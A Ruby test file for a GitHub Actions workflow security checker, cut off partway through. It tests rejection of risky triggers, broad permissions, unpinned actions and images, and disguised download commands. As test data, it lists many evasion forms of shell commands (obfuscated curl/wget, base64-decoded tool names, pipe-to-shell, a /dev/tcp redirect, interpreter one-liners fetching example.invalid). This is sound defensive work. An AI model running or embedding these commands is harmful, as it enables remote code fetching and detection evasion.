#!/usr/bin/env ruby
# frozen_string_literal: true

require "fileutils"
require "minitest/autorun"
require "tmpdir"
require_relative "check-github-actions"

class WorkflowSecurityCheckerTest < Minitest::Test
  SHA = "a" * 40
  DIGEST = "b" * 64
  EVIL_WORKFLOW = <<~YAML.freeze
    name: hidden
    on: pull_request_target
    permissions: { contents: write }
    jobs:
      test:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@v4
  YAML

  def test_accepts_quoted_keys_and_preceding_version_annotation
    errors = check(<<~YAML)
      name: secure
      "on": { "push": null }
      "permissions": { "contents": "read" }
      jobs:
        test:
          runs-on: ubuntu-latest
          "permissions": { "contents": "read" }
          steps:
            # v4.4.0
            - "uses": >-
                actions/checkout@#{SHA}
            - { "uses": "docker://alpine@sha256:#{DIGEST}" }
    YAML

    assert_empty errors
  end

  def test_accepts_inline_annotations_in_block_flow_and_folded_yaml
    errors = check(<<~YAML)
      name: secure
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
            - { name: "literal # is quoted", "uses": "actions/cache@#{SHA}" } # v2.9.3
            - "uses": >- # master
                dtolnay/rust-toolchain@#{SHA}
              with: { "toolchain": "1.82.0" }
            - "uses": "actions/checkout@\\
                #{SHA}" # v1.2.3-rc.1+build.5
    YAML

    assert_empty errors
  end

  def test_rejects_verified_quoted_uses_and_inline_permission_bypass
    errors = check(<<~YAML)
      name: bypass
      "on": { "pull_request": null }
      "permissions": { "contents": "write" }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@v4" # v4
    YAML

    assert_error errors, "top-level permissions must contain only contents: read"
    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_rejects_flow_style_risky_triggers
    %w[pull_request_target workflow_run].each do |trigger|
      errors = check(base_workflow(on: %({ "#{trigger}": {} })))
      assert_error errors, "uses #{trigger}"
    end
  end

  def test_rejects_job_write_permission_in_pull_request_workflow
    errors = check(<<~YAML)
      name: permissions
      on: [pull_request]
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          "permissions": { "pull-requests": "write" }
          steps: []
    YAML

    assert_error errors, "grants pull-requests: write"
  end

  def test_rejects_read_all_and_write_all_permissions
    %w[read-all write-all].each do |permission|
      errors = check(base_workflow(permissions: %Q{"#{permission}"}))
      assert_error errors, "must not use #{permission}"
    end
  end

  def test_rejects_aliases_anchors_tags_merge_keys_and_duplicate_keys
    cases = {
      "YAML anchors are not supported" => "permissions: &permissions { contents: read }\n",
      "YAML aliases are not supported" => "permissions: &permissions { contents: read }\ncopy: *permissions\n",
      "explicit YAML tags are not supported" => "permissions: !!map { contents: read }\n",
      "YAML merge keys are not supported" => "permissions: { contents: read }\nextra: { <<: { contents: read } }\n",
      "duplicate mapping key \"permissions\"" => "permissions: { contents: read }\n\"permissions\": { contents: read }\n"
    }

    cases.each do |message, addition|
      errors = check("name: invalid\non: push\n#{addition}jobs: {}\n")
      assert_error errors, message
    end
  end

  def test_requires_a_real_adjacent_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}"
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_rejects_invalid_version_annotation_text
    invalid_annotations = [
      "this-is-not-a-version",
      "",
      "#123",
      "release #{SHA} is pinned",
      SHA,
      "v4.4",
      "Master"
    ]

    invalid_annotations.each do |annotation|
      errors = check(<<~YAML)
        name: annotation
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@#{SHA} # #{annotation}
      YAML

      assert_error errors, "pinned action needs an adjacent version comment"
    end
  end

  def test_does_not_borrow_comments_from_another_yaml_element
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - name: "quoted # v4.4.0"
              run: echo previous # v4.4.0
              # v4.4.0
            - uses: actions/checkout@#{SHA}
    YAML

    assert_error errors, "pinned action needs an adjacent version comment"
  end

  def test_does_not_treat_a_hash_inside_the_value_as_a_version_comment
    errors = check(<<~YAML)
      name: annotation
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - "uses": "actions/checkout@#{SHA}# v4"
    YAML

    assert_error errors, "unsupported uses reference"
  end

  def test_rejects_a_mutable_folded_action_reference
    errors = check(<<~YAML)
      name: folded
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4
                actions/checkout@v4
    YAML

    assert_error errors, "action reference must be a full commit SHA"
  end

  def test_checks_flow_containers_and_docker_pull_semantically
    errors = check(<<~YAML)
      name: containers
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine:latest" }
          steps:
            - { "run": "docker pull ubuntu:latest" }
    YAML

    assert_error errors, "container image must use an immutable sha256 digest"
    assert_error errors, "pulls a container image without an immutable sha256 digest"
  end

  def test_accepts_digest_pinned_flow_containers_and_docker_pull
    errors = check(<<~YAML)
      name: containers
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          container: { "image": "alpine@sha256:#{DIGEST}" }
          steps:
            - { "run": "docker pull ubuntu@sha256:#{DIGEST}" }
    YAML

    assert_empty errors
  end

  def test_checks_exact_runtime_versions_in_the_same_step
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "actions/setup-node@#{SHA}", with: { "node-version": "24" } } # v4
            - uses: "dtolnay/rust-toolchain@#{SHA}" # master
              with: { "toolchain": "stable" }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_runtime_policies_canonicalize_ascii_owner_and_repository_case
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SHA}", with: { "node-version": "latest" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SHA}", with: { "node-version": "24" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SHA}", with: { "node-version": "24.x" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{SHA}", with: { "toolchain": "stable" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{SHA}", with: { "toolchain": "1.82" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{SHA}", with: { "toolchain": "nightly" } } # master
    YAML

    assert_equal 3, errors.count { |error| error.include?("setup-node runtime") }
    assert_equal 3, errors.count { |error| error.include?("Rust toolchain") }
  end

  def test_case_varied_runtime_actions_accept_exact_pinned_versions
    errors = check(<<~YAML)
      name: runtimes
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { uses: "ACTIONS/setup-node@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "actions/SETUP-NODE@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "AcTiOnS/SeTuP-NoDe@#{SHA}", with: { "node-version": "24.1.2" } } # v4.4.0
            - { uses: "DTOLNAY/rust-toolchain@#{SHA}", with: { "toolchain": "1.82.0" } } # master
            - { uses: "dtolnay/RUST-TOOLCHAIN@#{SHA}", with: { "toolchain": "1.82.0" } } # master
            - { uses: "DtOlNaY/RuSt-ToOlChAiN@#{SHA}", with: { "toolchain": "1.82.0" } } # master
    YAML

    assert_empty errors
  end

  def test_action_identity_canonicalization_preserves_other_uses_namespaces
    errors = check(<<~YAML)
      name: identity boundaries
      on: push
      permissions: { contents: read }
      jobs:
        test:
          uses: Actions/setup-node/.github/workflows/Release.YML@#{SHA} # v1.2.3
        steps:
          runs-on: ubuntu-latest
          steps:
            - uses: Actions/setup-node/Nested-Action@#{SHA} # v1.2.3
            - uses: DTOLNAY/rust-toolchain/Nested-Action@#{SHA} # v1.2.3
            - uses: ./Actions/setup-node
            - uses: ./DTOLNAY/rust-toolchain
            - uses: docker://alpine@sha256:#{DIGEST}
    YAML

    assert_empty errors
  end

  def test_rejects_ambiguous_remote_action_authorities
    references = [
      "Actıons/setup-node@#{SHA}",
      "actions/setuр-node@#{SHA}",
      "actions%2Fsetup-node/action@#{SHA}",
      "actions/setup-node%2Faction@#{SHA}",
      "actions/setup-node/%2ENested@#{SHA}",
      "actions//setup-node@#{SHA}",
      "/actions/setup-node@#{SHA}",
      "actions/setup-node/@#{SHA}",
      " actions/setup-node@#{SHA}",
      "actions/setup-node@#{SHA} "
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous identities
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_remote_action_subpaths
    references = [
      "actions/setup-node/.@#{SHA}",
      "actions/setup-node/foo/..@#{SHA}",
      "DTOLNAY/rust-toolchain/.@#{SHA}",
      "DtOlNaY/RuSt-ToOlChAiN/foo/..@#{SHA}",
      "actions/setup-node/foo//bar@#{SHA}",
      "actions/setup-node/foo\\bar@#{SHA}",
      "actions/setup-node/%2e@#{SHA}",
      "actions/setup-node/%2E%2E@#{SHA}",
      "actions/setup-node/%2f@#{SHA}",
      "actions/setup-node/%5c@#{SHA}",
      "actions/setup-node/C:@#{SHA}",
      "actions/setup-node/NUL@#{SHA}",
      "actions/setup-node/com1.txt@#{SHA}",
      "actions/setup-node/trailing.@#{SHA}",
      "actions/setup-node/trailing @#{SHA}",
      "actions/setup-node/control\u0001@#{SHA}",
      "actions/setup-node/\u2024@#{SHA}",
      "actions/setup-node/\uFF0E@#{SHA}",
      "actions/setup-node/foo\u2215bar@#{SHA}",
      "actions/setup-node/foo\u29F5bar@#{SHA}"
    ]
    steps = references.map { |reference| %Q{      - uses: #{reference.dump}\n} }.join
    errors = check(<<~YAML)
      name: ambiguous subpaths
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
      #{steps}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_rejects_ambiguous_reusable_workflow_subpaths
    references = [
      "owner/repository/.github/workflows/../workflows/release.yml@#{SHA}",
      "owner/repository/.github//workflows/release.yml@#{SHA}",
      "owner/repository/.github\\workflows\\release.yml@#{SHA}",
      "owner/repository/.github/workflows/release.yml.@#{SHA}",
      "owner/repository/.github/workflows/r\u0435lease.yml@#{SHA}"
    ]
    jobs = references.each_with_index.map do |reference, index|
      %Q{  call#{index}:\n    uses: #{reference.dump} # v1.2.3\n}
    end.join
    errors = check(<<~YAML)
      name: ambiguous reusable workflows
      on: push
      permissions: { contents: read }
      jobs:
      #{jobs}
    YAML

    assert_equal references.length, errors.count { |error| error.include?("unsupported uses reference") }
  end

  def test_accepts_portable_case_sensitive_nested_action_and_workflow_paths
    errors = check(<<~YAML)
      name: portable nested paths
      on: push
      permissions: { contents: read }
      jobs:
        reusable:
          uses: Owner/Repository/.github/workflows/Release_v1.yml@#{SHA} # v1.2.3
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: Owner/Repository/.github/actions/Nested-Action_1@#{SHA} # v1.2.3
            - uses: ./Actions/setup-node
            - uses: docker://alpine@sha256:#{DIGEST}
    YAML

    assert_empty errors
  end

  def test_canonical_action_identity_does_not_fold_path_or_ref
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/Nested/Case-Sensitive@Feature/Case-Sensitive"
    )

    assert_equal "owner/repo/Nested/Case-Sensitive", action.canonical_identity
    assert_equal "Feature/Case-Sensitive", action.ref
  end

  def test_canonical_action_identity_uses_the_validated_subpath
    checker = WorkflowSecurityChecker.new(".")
    action = checker.send(
      :remote_action_reference,
      "OwNeR/RePo/.github/actions/Nested-Action_1@#{SHA}"
    )

    assert_equal "owner/repo/.github/actions/Nested-Action_1", action.canonical_identity
  end

  def test_runtime_policy_does_not_canonicalize_input_names
    errors = check(<<~YAML)
      name: input names
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: ACTIONS/SETUP-NODE@#{SHA} # v4.4.0
              with: { Node-Version: 24.1.2 }
            - uses: DTOLNAY/RUST-TOOLCHAIN@#{SHA} # master
              with: { Toolchain: 1.82.0 }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_case_varied_runtime_policies_apply_to_yaml_scalar_styles
    errors = check(<<~YAML)
      name: scalar styles
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: >- # v4.4.0
                ACTIONS/SETUP-NODE@#{SHA}
              with:
                node-version: latest
            - uses: 'DTOLNAY/RUST-TOOLCHAIN@#{SHA}' # master
              with: { toolchain: stable }
    YAML

    assert_error errors, "setup-node runtime"
    assert_error errors, "Rust toolchain"
  end

  def test_rejects_curl_and_wget_in_quoted_and_multiline_run_values
    errors = check(<<~YAML)
      name: downloads
      on: push
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - { "run": "curl https://example.invalid/tool" }
            - run: >-
                wget https://example.invalid/tool
    YAML

    assert_equal 2, errors.count { |error| error.include?("downloads a script or binary") }
  end

  def test_rejects_static_download_command_equivalents
    commands = [
      %q{"curl" https://example.invalid/tool},
      %q{'wget' https://example.invalid/tool},
      %q{c"ur"l https://example.invalid/tool},
      %q{'w''g'et https://example.invalid/tool},
      %q{\c\u\r\l https://example.invalid/tool},
      %q{/usr/bin/"curl" https://example.invalid/tool},
      %q{env MODE=test "curl" https://example.invalid/tool},
      %q{command -- wget https://example.invalid/tool},
      %q{sudo -u root curl https://example.invalid/tool},
      %q{exec -c curl https://example.invalid/tool},
      %q{nohup wget https://example.invalid/tool},
      %q{time -p curl https://example.invalid/tool},
      %q{MODE=test curl https://example.invalid/tool},
      %q{tool=curl; "$tool" https://example.invalid/tool},
      %q{export tool=curl; "$tool" https://example.invalid/tool},
      %q{prefix=cur; "${prefix}l" https://example.invalid/tool},
      %q{( "curl" https://example.invalid/tool )},
      %q{printf ready && wget https://example.invalid/tool},
      %q{printf ready | curl https://example.invalid/tool},
      "curl \\\nhttps://example.invalid/tool"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_static_docker_pull_equivalents
    commands = [
      %q{docker "pull" alpine:latest},
      %q{"do""cker" pull alpine:latest},
      %q{\d\o\c\k\e\r p\ull alpine:latest},
      %q{/usr/bin/'docker' pull alpine:latest},
      %q{env MODE=test docker pull alpine:latest},
      %q{command -- docker "pull" alpine:latest},
      %q{sudo --preserve-env docker pull alpine:latest},
      %q{exec docker pull alpine:latest},
      %q{MODE=test docker pull alpine:latest},
      %q{verb=pull; docker "$verb" alpine:latest},
      %q{prefix=pu; docker "${prefix}ll" alpine:latest},
      %q{( docker pull alpine:latest )},
      %q{printf ready; docker pull alpine:latest},
      %q{docker --context prod pull --platform linux/amd64 alpine:latest},
      %q{docker pull "$IMAGE"},
      "docker \\\npull \\\nalpine:latest"
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_accepts_digest_pinned_static_docker_pull_equivalents
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker "pull" "#{image}"},
      %Q{env docker pull #{image}},
      %Q{docker --context prod pull --platform linux/amd64 #{image}},
      %Q{docker image pull #{image}}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_rejects_container_commands_that_implicitly_pull_mutable_images
    commands = [
      %q{docker run --rm alpine:latest},
      %q{docker container run -it --name demo alpine sh},
      %q{docker --context prod create --platform linux/amd64 alpine:3.20},
      %q{docker.exe container create --pull=missing alpine},
      %q{podman run --replace alpine:latest},
      %q{podman --url unix:///run/podman.sock container create --name demo alpine},
      %q{podman-remote --connection prod run --pull newer alpine:edge},
      %q{podman.exe create --tls-verify=false alpine}
    ]

    commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end
  end

  def test_rejects_mutable_podman_pulls_and_accepts_digest_pinned_pulls
    mutable_commands = [
      %q{podman pull alpine:latest},
      %q{podman image pull --arch amd64 alpine},
      %q{podman-remote --url unix:///run/podman.sock pull --retry 3 alpine:edge},
      %Q{podman pull alpine@sha256:#{DIGEST} busybox:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker pull -q #{image}},
      %Q{docker image pull --platform=linux/amd64 #{image}},
      %Q{podman pull --tls-verify=false #{image}},
      %Q{podman image pull --arch amd64 #{image}}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_accepts_digest_pinned_run_and_create_commands
    image = "registry.example.invalid/team/tool:release@sha256:#{DIGEST}"
    commands = [
      %Q{docker run --rm --platform linux/amd64 #{image}},
      %Q{docker container create -it --name demo #{image}},
      %Q{docker --context=prod create --pull never #{image}},
      %Q{podman run --replace --pull=never #{image}},
      %Q{podman --url unix:///run/podman.sock container create --name demo #{image}},
      %Q{podman-remote --connection=prod run --tls-verify=false #{image}}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_validates_images_used_by_docker_swarm_services
    mutable_commands = [
      %q{docker service create --name web nginx:latest},
      %q{docker service update --image nginx:latest web}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "nginx@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker service create --name web --with-registry-auth #{image}},
      %Q{docker service update --image=#{image} --force web},
      %q{docker service update --force web}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_validates_registry_images_resolved_by_manifest_commands
    mutable_commands = [
      %q{docker manifest inspect alpine:latest},
      %q{docker manifest create example.invalid/list:latest alpine:latest},
      %q{podman manifest inspect --tls-verify=false alpine:latest},
      %q{podman manifest add example.invalid/list:latest alpine:latest}
    ]
    mutable_commands.each do |command|
      assert_scan_error command, "container operation may fetch an image without an immutable sha256 digest"
    end

    image = "alpine@sha256:#{DIGEST}"
    pinned_commands = [
      %Q{docker manifest inspect --verbose #{image}},
      %Q{docker manifest create example.invalid/list:latest #{image}},
      %Q{podman manifest inspect --tls-verify=false #{image}},
      %Q{podman manifest add example.invalid/list:latest #{image}}
    ]
    pinned_commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_rejects_compose_operations_that_can_resolve_external_images
    commands = [
      %q{docker compose pull},
      %q{docker --context prod compose --file compose.yml up --detach},
      %q{docker-compose -f compose.yml run test},
      %q{docker-compose.exe --project-name ci create},
      %q{podman compose pull service},
      %q{podman-compose --file compose.yml up},
      %q{podman-compose.exe run test}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external configuration"
    end
  end

  def test_rejects_build_operations_whose_image_inputs_are_external
    commands = [
      %q{docker build .},
      %q{docker image build .},
      %q{docker builder build --pull .},
      %q{docker buildx build --platform linux/amd64 .},
      %q{docker buildx --builder remote build .},
      %q{docker buildx --config=/tmp/buildx bake release},
      %q{docker buildx bake release},
      %q{docker stack --orchestrator swarm deploy --compose-file compose.yml app},
      %q{podman build --pull .},
      %q{podman image build .},
      %q{podman farm build .},
      %q{podman farm --connection amd64 build .},
      %q{podman kube play pod.yml},
      %q{podman play kube pod.yml},
      %q{podman auto-update}
    ]

    commands.each do |command|
      assert_scan_error command, "may resolve images from external input"
    end
  end

  def test_container_argument_indirection_and_unknown_options_fail_closed
    commands = [
      %q{IMAGE=alpine:latest; docker run "$IMAGE"},
      %q{verb=run; docker "$verb" alpine:latest},
      %q{docker run "${IMAGE}"},
      %q{docker --mystery value run alpine:latest},
      %q{podman run --mystery value alpine:latest},
      %q{docker compose --file "$COMPOSE_FILE" pull}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_container_checks_apply_through_supported_command_wrappers
    commands = [
      %q{env MODE=test podman run alpine:latest},
      %q{command -- docker create alpine:latest},
      %q{sudo -n /usr/bin/podman pull alpine:latest},
      %q{exec /usr/bin/docker compose pull},
      %q{time -p docker container run --rm alpine:latest}
    ]

    commands.each do |command|
      findings = scan_command(command)
      assert findings.any? { |finding| finding.include?("without an immutable sha256 digest") || finding.include?("may resolve images") },
             "expected container finding for #{command.inspect}, got:\n#{findings.join("\n")}"
    end
  end

  def test_complete_command_allowlist_does_not_shadow_container_validation
    commands = [
      %q{docker.exe pull alpine:latest},
      %q{/usr/bin/podman-remote --connection prod run alpine:latest},
      %q{command -- /usr/local/bin/docker container create alpine:latest},
      %q{sudo -n podman manifest inspect alpine:latest},
      %q{docker-compose.exe --project-name ci up},
      %q{podman-compose --file compose.yml run test}
    ]

    commands.each do |command|
      findings = scan_command(command)
      assert findings.any? { |finding| finding.include?("without an immutable sha256 digest") || finding.include?("external configuration") },
             "expected semantic container validation for #{command.inspect}, got:\n#{findings.join("\n")}"
      refute findings.any? { |finding| finding.include?("invocation is outside the approved workflow command policy") },
             "expected the container parser, not the generic allowlist, for #{command.inspect}"
    end
  end

  def test_container_parser_does_not_reopen_command_construction_bypasses
    image = "alpine@sha256:#{DIGEST}"
    commands = [
      %Q{docker run #{image} sh -c 'wget https://example.invalid/tool'},
      %Q{podman create --entrypoint python3 #{image}},
      %Q{docker run --env RUBYOPT=-rsocket #{image}},
      %Q{podman run --env-host #{image}},
      %Q{docker service create --entrypoint sh #{image}},
      %Q{env MODE=test docker run #{image}},
      %Q{command -- docker run #{image} sh},
      %Q{docker run #{image} > /dev/tcp/example.invalid/443},
      %Q{image=#{image}; podman run "\$image"},
      %Q{docker exec running-container sh -c 'curl https://example.invalid/tool'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unreviewed_container_commands_that_do_not_use_the_semantic_paths
    commands = [
      %q{docker ps --format json},
      %q{docker image inspect alpine:latest},
      %q{docker container start demo},
      %q{docker compose config},
      %q{docker-compose ps},
      %q{podman images},
      %q{podman container start demo},
      %q{podman-compose down}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_downloaders_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null curl --version},
      %q{time --output=/dev/null wget --version},
      %q{time -ao /dev/null curl --version},
      %q{time -vo/dev/null wget --version},
      %q{time --format='%E' command -- curl --version},
      %q{time -- curl --version},
      %q{env -iuMODE command -p /usr/bin/time -p -o /dev/null curl --version},
      %q{env --chdir /tmp --unset=MODE time -o /dev/null curl --version},
      %q{nohup time --output /dev/null sudo --user=root wget --version},
      %q{sudo --askpass time -o /dev/null curl --version},
      %q{MODE=test time -o /dev/null curl --version > timing.log},
      %q{printf ready && ( time -o /dev/null curl --version )},
      "time -p -o \\\n/dev/null \\\n/usr/bin/curl --version"
    ]

    commands.each do |command|
      assert_scan_error command, "downloads a script or binary"
    end
  end

  def test_rejects_mutable_docker_pulls_hidden_by_wrapper_option_arguments
    commands = [
      %q{/usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{time --output=/dev/null docker image pull alpine:latest},
      %q{time -f '%E' env MODE=test docker pull alpine:latest},
      %q{command -- time -ap -o/dev/null docker pull alpine:latest},
      %q{nohup /usr/bin/time --verbose --output /dev/null sudo -nuroot docker pull alpine:latest},
      %q{sudo --reset-timestamp /usr/bin/time -o /dev/null docker pull alpine:latest},
      %q{printf ready | ( time --output /dev/null docker pull alpine:latest )}
    ]

    commands.each do |command|
      assert_scan_error command, "pulls a container image without an immutable sha256 digest"
    end
  end

  def test_rejects_shell_execution_from_all_input_sources
    commands = [
      %q{printf 'curl --version\n' | sh},
      %q{printf 'wget --version\n' | bash},
      %q{printf 'docker pull alpine:latest\n' | sh},
      %q{echo 'curl --version' | /bin/dash},
      %q{cat commands.sh | env -i /usr/bin/bash},
      %q{sh commands.sh},
      %q{/bin/bash < commands.sh},
      %q{pwsh -File commands.ps1},
      %q{cmd.exe /c commands.cmd},
      %q{zsh <<< 'curl --version'},
      "dash <<'SCRIPT'\nwget --version\nSCRIPT",
      %q{bash <(printf 'docker pull alpine:latest\n')},
      %q{printf 'curl --version\n' | time -p command -- sh},
      %q{cat <(printf 'wget --version\n') | sudo -- sh},
      %q{PAYLOAD='curl --version'; printf '%s\n' "$PAYLOAD" | nohup bash},
      %q{printf 'docker pull alpine:latest\n' | ( env MODE=test /bin/sh )},
      "printf 'curl --version\\n' | \\\n/usr/bin/time -p /bin/sh"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_wrappers_that_cannot_be_parsed_safely
    commands = [
      %q{time --unknown curl --version},
      %q{nohup -o /dev/null curl --version},
      %q{env --unknown docker pull alpine:latest},
      %q{command -x curl --version},
      %q{sudo --unknown wget --version},
      %q{sudo --login curl --version},
      %q{nice -n 5 curl --version},
      %q{timeout --signal KILL 5 docker pull alpine:latest},
      %q{xargs -n1 sh}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_accepts_parsed_wrappers_and_non_shell_pipeline_controls
    commands = [
      %q{time -p printf ready},
      %q{/usr/bin/time --output=/dev/null -- printf ready},
      %q{command -p printf ready},
      %q{command -pv curl},
      %q{env -iuMODE printf ready},
      %q{sudo -n -u root printf ready},
      %q{exec -cl printf ready},
      %q{nohup -- printf ready},
      %q{printf ready | sed -n 1p},
      %q{echo ready | cat},
      %q{cat input.txt | grep needle}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_fails_closed_for_dynamic_downloader_and_docker_construction
    commands = [
      %q{$(printf c)url https://example.invalid/tool},
      %q{x=$(printf curl); "$x" https://example.invalid/tool},
      %q{d=do; k=cker; "$d$k" pull ubuntu:latest},
      %q{docker $(printf pull) ubuntu:latest},
      %q{`printf wget` https://example.invalid/tool},
      %q{${tool:-curl} https://example.invalid/tool},
      %q{$'\x63\x75\x72\x6c' https://example.invalid/tool},
      %q{bash -lc '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{eval '$(printf Y3VybA== | base64 -d) https://example.invalid/tool'},
      %q{alias fetch='$(printf Y3VybA== | base64 -d)'; fetch https://example.invalid/tool},
      %q{fetch() { "$1" "$2"; }; fetch curl https://example.invalid/tool},
      %q{env -S 'docker pull alpine:latest'},
      %q{for tool in curl; do "$tool" https://example.invalid/tool; done},
      %q{case "$tool" in curl) echo selected;; esac},
      %q{'curl https://example.invalid/tool},
      "cat <<'SCRIPT'\ncurl https://example.invalid/tool\nSCRIPT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_unsupported_dynamic_syntax_without_candidate_names
    commands = [
      %q{value=$(printf harmless)},
      %q{printf '%s\n' "$HOME"},
      %q{printf '%s\n' '${{ github.ref }}'},
      %q{bash -c 'printf ready'},
      %q{eval 'printf ready'},
      %q{alias say=printf; say ready},
      %q{function say { printf ready; }; say},
      %q{source ./environment.sh},
      %q{. ./environment.sh},
      %q{xargs printf},
      %q{hash -p /usr/bin/printf say},
      %q{printf '%s\n' *.txt},
      %q{printf '%s\n' {one,two}},
      "cat <<'TEXT'\nplain text\nTEXT"
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_interpreters_and_extensible_command_runners
    commands = [
      %q{ruby -e 'exec "curl", "https://example.invalid/tool"'},
      %q{/usr/bin/ruby --eval 'system("wget", "https://example.invalid/tool")'},
      %q{python -c 'import urllib.request; urllib.request.urlopen("https://example.invalid")'},
      %q{python3 scripts/download.py},
      %q{node -e 'fetch("https://example.invalid/tool")'},
      %q{/usr/local/bin/node --eval 'require("child_process").execFileSync("curl", ["https://example.invalid"])'},
      %q{perl -e 'exec "wget", "https://example.invalid/tool"'},
      %q{awk 'BEGIN { system("curl https://example.invalid/tool") }'},
      %q{gawk 'BEGIN { |"wget https://example.invalid/tool" }'},
      %q{make -f scripts/unsafe.mk download},
      %q{gmake --file=scripts/unsafe.mk download},
      %q{git -c 'alias.fetch=!curl https://example.invalid/tool' fetch},
      %q{git --exec-path=./scripts fetch},
      %q{npm exec -- curl https://example.invalid/tool},
      %q{npm run download},
      %q{npx curl https://example.invalid/tool},
      %q{pnpm exec curl https://example.invalid/tool},
      %q{pnpm dlx malicious-package},
      %q{pnpm --filter @anastro/web exec node scripts/download.mjs},
      %q{strace -o trace.log curl https://example.invalid/tool},
      %q{script -q -c 'curl https://example.invalid/tool' transcript},
      %q{unshare --map-root-user curl https://example.invalid/tool},
      %q{cargo run --bin downloader},
      %q{docker run --rm alpine:latest sh -c 'wget https://example.invalid/tool'},
      %q{sed -n '1e curl https://example.invalid/tool' input.txt}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_runner_construction_and_argument_indirection
    commands = [
      %q{interpreter=ruby; "$interpreter" -e 'exec "curl", "https://example.invalid/tool"'},
